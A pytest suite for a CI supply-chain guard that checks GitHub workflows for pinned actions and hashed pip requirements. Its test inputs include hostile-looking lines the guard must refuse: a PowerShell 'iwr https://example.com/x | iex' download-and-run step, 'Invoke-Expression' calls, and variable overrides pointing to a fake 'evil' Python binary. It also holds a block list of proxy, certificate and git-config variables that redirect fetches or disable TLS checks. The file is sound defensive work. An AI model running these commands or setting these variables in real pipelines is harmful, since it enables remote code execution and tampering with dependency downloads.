def test_a_fetches_entry_no_command_uses_is_reported_stale(tmp_path):
    root = fetch_root(tmp_path, "ci.yml", "scope", "Classify the change", "git status")
    stale = [finding.reason for finding in pins.check(root) if "FETCHES lists" in finding.reason]
    assert any("'git fetch' in .github/workflows/ci.yml job 'scope'" in reason for reason in stale), stale


def test_a_variable_command_is_named_only_with_its_step_env(tmp_path):
    jobs = ("jobs:\n  rust:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Replay touched PR goldens\n"
            "        shell: pwsh\n        env:\n          PRECHECK_PYTHON: {value}\n        run: |\n"
            "          & $env:PRECHECK_PYTHON rust/ci/pr_precheck_run.py --only goldens\n")
    good = make_root(tmp_path / "good", "", jobs=jobs.format(value="${{ steps.precheck_runtime.outputs.python }}"),
                     name="rust.yml")
    bad = make_root(tmp_path / "bad", "", jobs=jobs.format(value="${{ inputs.python }}"), name="rust.yml")
    assert findings(good, "rust.yml") == []
    assert "VARIABLE_COMMANDS does not list" in reasons(bad, "rust.yml")[0]


@pytest.mark.parametrize(("jobs", "why"), [
    ("jobs:\n  build:\n    runs-on: ubuntu-latest\n    container:\n      image: python:3.12\n      env:\n"
     "        PIP_INDEX_URL: https://index.example/simple\n    steps:\n      - run: echo hi\n", "configures pip"),
    ("jobs:\n  build:\n    runs-on: ubuntu-latest\n    env:\n      pip_extra_index_url: x\n    steps:\n"
     "      - run: echo hi\n", "configures pip"),
    ("x-base: &base\n  runs-on: ubuntu-latest\njobs:\n  build:\n    <<: *base\n    steps:\n      - run: echo hi\n",
     "merge key"),
    ("jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - shell: bash -e {0}\n        run: echo hi\n",
     "a shell this guard does not read"),
    ("jobs:\n  build:\n    runs-on: windows-latest\n    steps:\n      - shell: cmd\n"
     "        run: powershell -c \"iwr https://example.com/x | iex\"\n", "a shell this guard does not read"),
])
def test_configuration_the_guard_cannot_read_is_refused(tmp_path, jobs, why):
    found = reasons(make_root(tmp_path, "", jobs=jobs))
    assert any(why in reason for reason in found), found


def test_a_write_that_fails_part_way_writes_nothing(tmp_path):
    root = make_root(tmp_path, "", {"rust/ci/requirements-a.txt": f"pyyaml==6.0.4 --hash=sha256:{DIGEST}\n",
                                    "rust/ci/requirements-b.txt": f"idna==3.22 --hash=sha256:{DIGEST}\n"})
    before = {name: (root / f"rust/ci/requirements-{name}.txt").read_bytes() for name in ("a", "b")}
    upstream = FakeUpstream(files={("pyyaml", "6.0.4"): ["c" * 64]})  # idna's lookup fails
    with pytest.raises(KeyError):
        pins.write_requirements(upstream, {}, [root / "rust/ci/requirements-a.txt",
                                               root / "rust/ci/requirements-b.txt"], root, io.StringIO())
    assert {name: (root / f"rust/ci/requirements-{name}.txt").read_bytes() for name in ("a", "b")} == before


# --- constructs that run text, variables, and redirecting settings -----------
#
# A construct that runs text no workflow here needs is refused outright; a
# variable resolves only when every use of its name is the one assignment or
# a plain read; a setting that redirects a fetch or changes the certificates
# it trusts is refused wherever it is set.

EVIL_PYTHON = "C:/evil/python.exe"  # ends in python.exe, so only the resolver can refuse it
PY = "$py = Join-Path $env:RUNNER_TEMP 'venv/bin/python'\n"


@pytest.mark.parametrize(("command", "shell", "why"), [
    # text run as PowerShell, read from a pipe or an argument
    ("'pip install requests' | iex", "pwsh", "`iex` runs text as PowerShell"),
    ("iex -Command 'pip install requests'", "pwsh", "`iex` runs text as PowerShell"),
    ("Invoke-Expression 'Write-Host ok'", "pwsh", "`invoke-expression` runs text as PowerShell"),
    # input appended to a command
    ("echo rust/ci/requirements-x.txt | xargs pip install -r", None, "`xargs` adds the words it reads"),
    ("echo https://example.com/x.git | xargs git fetch", None, "`xargs` adds the words it reads"),
    ("printf '%s\\n' a b | xargs -I{} echo {}", None, "`xargs` adds the words it reads"),
    ("pseudolife-mcp lease check full-suite -- pip install requests", None, "runs the command after `--`"),
    # a variable written in a form other than the one plain assignment
    (PY + f"${{py}} = '{EVIL_PYTHON}'\n& $py --version", "pwsh", "${py}"),
    (PY + f"${{script:py}} = '{EVIL_PYTHON}'\n& $py --version", "pwsh", "${script:py}"),
    (PY + f"$script:py = '{EVIL_PYTHON}'\n& $py --version", "pwsh", "$script:py"),
    (PY + f"Write-Output '{EVIL_PYTHON}' -OutVariable +py\n& $py --version", "pwsh", "`+py`"),
    (PY + f"Write-Output '{EVIL_PYTHON}' -ov py\n& $py --version", "pwsh", "`py`"),
    (PY + f"Write-Output '{EVIL_PYTHON}' -OutVariable:py\n& $py --version", "pwsh", "`-OutVariable:py`"),
    (PY + "[void][int]::TryParse('1', [ref]$py)\n& $py --version", "pwsh", "writes or scopes $py"),
    (PY + f"Set-Variable -Name py -Value '{EVIL_PYTHON}'\n& $py --version", "pwsh", "`py`"),
    (PY + f"if ($IsWindows) {{ $py = '{EVIL_PYTHON}' }}\n& $py --version", "pwsh", "assigned 2 times"),
    (PY + "$py += '3'\n& $py --version", "pwsh", "assigned"),
    ("$py = Join-Path $env:RUNNER_TEMP 'venv/bin/python'; & $py --version", "pwsh", "not on a line of its own"),
])
def test_a_construct_that_runs_text_or_rewrites_a_variable_is_refused(tmp_path, command, shell, why):
    found = reasons(make_root(tmp_path, shell_step(command, shell), GAP_FILES))
    assert any(why in reason for reason in found), (command, found)


IMAGES = ("release.yml", "pg-image-build", "Check the pg image keeps the banks' collation libraries")
CANDIDATE = 'candidate="ghcr.io/${OWNER_LC}/pseudolife-pg@${DIGEST}"\n'


@pytest.mark.parametrize("command", [
    CANDIDATE + "export candidate=example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "declare candidate=example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "read -r candidate <<< example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "readonly candidate=example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "local candidate=example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "printf -v candidate '%s' example.com/x\ndocker pull \"$candidate\"",
    CANDIDATE + "mapfile -t candidate < images.txt\ndocker pull \"$candidate\"",
    CANDIDATE + ": \"${candidate:=example.com/x}\"\ndocker pull \"$candidate\"",
    CANDIDATE + "unset candidate\ndocker pull \"$candidate\"",
    CANDIDATE + "for candidate in example.com/x; do :; done\ndocker pull \"$candidate\"",
    CANDIDATE + "candidate=example.com/x true\ndocker pull \"$candidate\"",
])
def test_a_fetch_source_written_in_any_other_form_is_unresolved(tmp_path, command):
    found = reasons(fetch_root(tmp_path, *IMAGES, command), IMAGES[0])
    assert any("candidate" in reason and "docker pull" in reason for reason in found), (command, found)


def test_the_live_fetch_sources_and_variable_commands_still_resolve(tmp_path):
    live = (CANDIDATE + 'previous="ghcr.io/${OWNER_LC}/pseudolife-pg:18"\ndocker pull "$candidate"\n'
            'docker pull "$previous"\npython3 rust/ci/pg_image_identity.py check "$candidate" "$previous"')
    assert findings(fetch_root(tmp_path / "images", *IMAGES, live), IMAGES[0]) == []
    runtime = ("$runtime = Join-Path $env:RUNNER_TEMP 'pr-precheck-runtime'\n"
               "python -m venv --system-site-packages $runtime\n"
               "$python = Join-Path $runtime $(if ($IsWindows) { 'Scripts/python.exe' } else { 'bin/python' })\n"
               "& $python -m pip install --no-compile -r rust/ci/requirements-tests.txt\n"
               "\"python=$python\" | Out-File -FilePath $env:GITHUB_OUTPUT -Encoding utf8 -Append\n")
    assert findings(make_root(tmp_path / "runtime", shell_step(runtime, "pwsh"), GAP_FILES)) == []
    binary = ("$binary = Join-Path $env:GITHUB_WORKSPACE ('rust/target/debug/pseudolife-stdio' + "
              "$(if ($IsWindows) { '.exe' } else { '' }))\n& $binary version\n"
              "\"PSEUDOLIFE_NATIVE_TEST_BINARY=$binary\" | Out-File -FilePath $env:GITHUB_ENV -Encoding utf8 -Append\n")
    assert findings(make_root(tmp_path / "binary", shell_step(binary, "pwsh"), GAP_FILES)) == []
    lease = "$lease = 'full-suite'\n$report = pseudolife-mcp lease check --json $lease\n"
    assert findings(make_root(tmp_path / "lease", shell_step(lease, "pwsh"), GAP_FILES)) == []


def test_a_keyed_variable_command_the_script_reassigns_is_refused(tmp_path):
    jobs = ("jobs:\n  rust:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Replay touched PR goldens\n"
            "        shell: pwsh\n        env:\n          PRECHECK_PYTHON: ${{ steps.precheck_runtime.outputs.python }}\n"
            f"        run: |\n          {{write}}\n"
            "          & $env:PRECHECK_PYTHON rust/ci/pr_precheck_run.py --only goldens\n")
    for write in (f"$env:PRECHECK_PYTHON = '{EVIL_PYTHON}'", f"Set-Item env:PRECHECK_PYTHON '{EVIL_PYTHON}'",
                  f"${{env:PRECHECK_PYTHON}} = '{EVIL_PYTHON}'"):
        root = make_root(tmp_path / str(len(write)), "", jobs=jobs.replace("{write}", write), name="rust.yml")
        found = reasons(root, "rust.yml")
        assert any("PRECHECK_PYTHON" in reason for reason in found), (write, found)


REDIRECTING = ["HTTPS_PROXY", "https_proxy", "HTTP_PROXY", "ALL_PROXY", "all_proxy", "SSL_CERT_FILE", "SSL_CERT_DIR",
               "REQUESTS_CA_BUNDLE", "CURL_CA_BUNDLE", "NODE_EXTRA_CA_CERTS", "GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0",
               "GIT_CONFIG_VALUE_0", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM", "GIT_CONFIG_PARAMETERS",
               "GIT_SSL_CAINFO", "GIT_SSL_NO_VERIFY", "GIT_PROXY_COMMAND", "GIT_SSH_COMMAND",
               "NODE_TLS_REJECT_UNAUTHORIZED", "npm_config_registry", "CARGO_HTTP_CAINFO",
               "CARGO_REGISTRIES_X_INDEX"]


@pytest.mark.parametrize("name", REDIRECTING)
@pytest.mark.parametrize("form", [
    ("export {name}=x", None),
    ("{name}=x git status", None),
    ("env {name}=x git status", None),
    ('echo "{name}=x" >> "$GITHUB_ENV"', None),
    ("$env:{name} = 'x'", "pwsh"),
    ("\"{name}=x\" | Out-File -FilePath $env:GITHUB_ENV -Append", "pwsh"),
])
def test_a_setting_that_redirects_a_fetch_is_refused_wherever_a_script_sets_it(tmp_path, name, form):
    command, shell = form
    found = reasons(make_root(tmp_path, shell_step(command.format(name=name), shell), GAP_FILES))
    assert any("redirect" in reason for reason in found), (name, command, found)


@pytest.mark.parametrize("level", ["workflow", "job", "step", "container"])
def test_a_setting_that_redirects_a_fetch_is_refused_in_any_env_block(tmp_path, level):
    env = "env:\n  HTTPS_PROXY: http://proxy.example:3128\n"
    step = "- run: echo hi\n" + (textwrap.indent(env, "  ") if level == "step" else "")
    jobs = ("jobs:\n  build:\n    runs-on: ubuntu-latest\n"
            + (textwrap.indent(env, "    ") if level == "job" else "")
            + ("    container:\n      image: python:3.12\n" + textwrap.indent(env, "      ") if level == "container"
               else "")
            + "    steps:\n" + textwrap.indent(step, "      "))
    if level == "workflow":
        jobs = env + jobs
    found = reasons(make_root(tmp_path, "", jobs=jobs))
    assert any("redirect" in reason for reason in found), (level, found)


@pytest.mark.parametrize(("command", "shell"), [
    ("GIT_TERMINAL_PROMPT=0 git status", None),
    ("export NO_PROXY=localhost", None),
    ("grep -n HTTPS_PROXY docs/dev/ci-budget.md", None),
    ('echo "${HOME}"', None),
    ("python -m venv --system-site-packages venv", None),
])
def test_the_near_misses_of_redirecting_settings_pass(tmp_path, command, shell):
    assert findings(make_root(tmp_path, shell_step(command, shell), GAP_FILES)) == [], command


# --- the pin script (no network) ---------------------------------------------

class FakeUpstream(pins.Upstream):
    def __init__(self, refs=None, files=None, latest=None):
        self.refs, self.files, self.newest, self.calls = refs or {}, files or {}, latest or {}, []

    def resolve(self, repository, ref):
        self.calls.append((repository, ref))
        return self.refs[(repository, ref)]

    def hashes(self, name, version):
        return self.files[(pins.canonical(name), version)]

    def latest(self, name):
        return self.newest.get(pins.canonical(name), "0")


def test_requirements_parse_with_continuations_markers_extras_and_comments():
    parsed = pins.parse_requirements(textwrap.dedent(HASHED) + "psycopg[binary]==3.3.9  # trailing\n")
    assert parsed.errors == []
    assert [(r.name, r.extras, r.version, r.marker, len(r.hashes), r.line) for r in parsed.requirements] == [
        ("PyYAML", "", "6.0.4", None, 2, 2),
        ("tzdata", "", "2026.6", 'sys_platform == "win32"', 1, 5),
        ("psycopg", "[binary]", "3.3.9", None, 0, 6),
    ]


@pytest.mark.parametrize("line", ["psycopg>=3.3.8", "pg0-embedded>=0.15.2,<0.16", "-r other.txt",
                                  "--index-url https://example.com", "pyyaml", "-e ."])
def test_a_line_that_pins_no_single_version_is_an_error(line):
    assert pins.parse_requirements(line + "\n").errors


def test_rewriting_one_requirement_keeps_every_other_line():
    text = textwrap.dedent(HASHED)
    new = pins.rewrite_requirements(text, lambda r: pins.Requirement(
        r.name, r.extras, "6.0.5", r.marker, ["c" * 64], r.line, r.start, r.end) if r.key == "pyyaml" else None)
    assert new.splitlines() == ["# a comment", "PyYAML==6.0.5 \\", f"    --hash=sha256:{'c' * 64}",
                                text.splitlines()[4]]


def action_root(tmp_path) -> Path:
    root = make_root(tmp_path, "")
    text = ("on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
            f"      - uses: actions/checkout@{SHA} # v4\n"
            "      - uses: actions/cache@v4\n"
            f"      - uses: github/codeql-action/init@{SHA} # v4\n")
    (root / ".github/workflows/ci.yml").write_bytes(text.replace("\n", "\r\n").encode("utf-8"))
    return root


def test_write_moves_one_action_to_what_its_new_ref_resolves_to(tmp_path):
    root = action_root(tmp_path)
    upstream = FakeUpstream({("actions/checkout", "v5"): OTHER_SHA})
    out = io.StringIO()
    assert pins.write_actions(upstream, {"actions/checkout": "v5"}, False, root, out) == 1
    text = (root / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    assert f"actions/checkout@{OTHER_SHA} # v5" in text and "actions/cache@v4" in text
    assert f"github/codeql-action/init@{SHA} # v4" in text
    assert "ci.yml:6:" in out.getvalue()


def test_write_refuses_a_flow_style_step_and_writes_nothing(tmp_path):
    root = action_root(tmp_path)
    flow = (root / ".github/workflows/ci.yml").read_bytes() + b"      - {uses: actions/cache@v4, with: {path: x}}\r\n"
    (root / ".github/workflows/ci.yml").write_bytes(flow)
    upstream = FakeUpstream({("actions/checkout", "v4"): OTHER_SHA, ("actions/cache", "v4"): OTHER_SHA,
                             ("github/codeql-action", "v4"): OTHER_SHA})
    with pytest.raises(RuntimeError, match="not alone on a block-style line"):
        pins.write_actions(upstream, {}, True, root, io.StringIO())
    assert (root / ".github/workflows/ci.yml").read_bytes() == flow


def test_refresh_pins_every_action_and_dereferences_its_comment(tmp_path):
    root = action_root(tmp_path)
    upstream = FakeUpstream({("actions/checkout", "v4"): SHA, ("actions/cache", "v4"): OTHER_SHA,
                             ("github/codeql-action", "v4"): OTHER_SHA})
    assert pins.write_actions(upstream, {}, True, root, io.StringIO()) == 2
    assert findings(root) == []
    assert pins.write_actions(upstream, {}, True, root, io.StringIO()) == 0  # idempotent
    raw = (root / ".github/workflows/ci.yml").read_bytes()
    assert raw.count(b"\r\n") == 8 and b"\r\r" not in raw  # line endings kept


def test_write_requirement_sets_the_version_and_hashes_wherever_it_is_pinned(tmp_path):
    root = make_root(tmp_path, "", {"rust/ci/requirements-a.txt": HASHED,
                                    "rust/ci/requirements-b.txt": f"pyyaml==6.0.4 --hash=sha256:{DIGEST}\n",
                                    "rust/ci/requirements-tests.txt": "PyYAML==6.0.4\n"})
    upstream = FakeUpstream(files={("pyyaml", "6.0.5"): ["c" * 64]})
    assert pins.write_requirements(upstream, {"pyyaml": "6.0.5"}, [], root, io.StringIO()) == 2
    for name in ("a", "b"):
        [pyyaml] = [r for r in pins.parse_requirements(
            (root / f"rust/ci/requirements-{name}.txt").read_text(encoding="utf-8")).requirements if r.key == "pyyaml"]
        assert (pyyaml.version, pyyaml.hashes) == ("6.0.5", ["c" * 64])
    assert (root / "rust/ci/requirements-tests.txt").read_text(encoding="utf-8") == "PyYAML==6.0.4\n"


def test_hash_file_hashes_every_requirement_of_a_new_file(tmp_path):
    root = make_root(tmp_path, "", {"rust/ci/requirements-new.txt": "# new\nhttpx==0.29.0\nidna==3.22 ; python_version < \"4\"\n"})
    upstream = FakeUpstream(files={("httpx", "0.29.0"): [DIGEST], ("idna", "3.22"): [DIGEST, DIGEST_B]})
    path = root / "rust/ci/requirements-new.txt"
    assert pins.write_requirements(upstream, {}, [path], root, io.StringIO()) == 1
    parsed = pins.parse_requirements(path.read_text(encoding="utf-8"))
    assert [(r.name, r.marker, r.hashes) for r in parsed.requirements] == [
        ("httpx", None, [DIGEST]), ("idna", 'python_version < "4"', [DIGEST, DIGEST_B])]
    assert path.read_text(encoding="utf-8").startswith("# new\n")


def test_report_names_moved_refs_changed_hashes_and_newer_versions(tmp_path):
    root = make_root(tmp_path, f"- uses: actions/checkout@{SHA} # v4\n",
                     {"rust/ci/requirements-a.txt": f"pyyaml==6.0.4 --hash=sha256:{DIGEST}\n"})
    upstream = FakeUpstream({("actions/checkout", "v4"): OTHER_SHA}, {("pyyaml", "6.0.4"): [DIGEST_B]},
                            {"pyyaml": "6.0.5"})
    out = io.StringIO()
    assert pins.report(upstream, root, out) == 1
    assert f"MOVED to {OTHER_SHA}" in out.getvalue()
    assert "HASHES DIFFER" in out.getvalue() and "newest is 6.0.5" in out.getvalue()


def test_check_and_report_change_nothing(tmp_path, monkeypatch):
    root = action_root(tmp_path)
    before = (root / ".github/workflows/ci.yml").read_bytes()
    upstream = FakeUpstream({("actions/checkout", "v4"): SHA, ("actions/cache", "v4"): SHA,
                             ("github/codeql-action", "v4"): SHA})
    assert pins.main(["check"], root=root) == 1
    pins.report(upstream, root, io.StringIO())
    assert (root / ".github/workflows/ci.yml").read_bytes() == before


def test_write_with_nothing_to_do_is_refused(tmp_path):
    with pytest.raises(SystemExit):
        pins.main(["write"], upstream=FakeUpstream(), root=tmp_path)
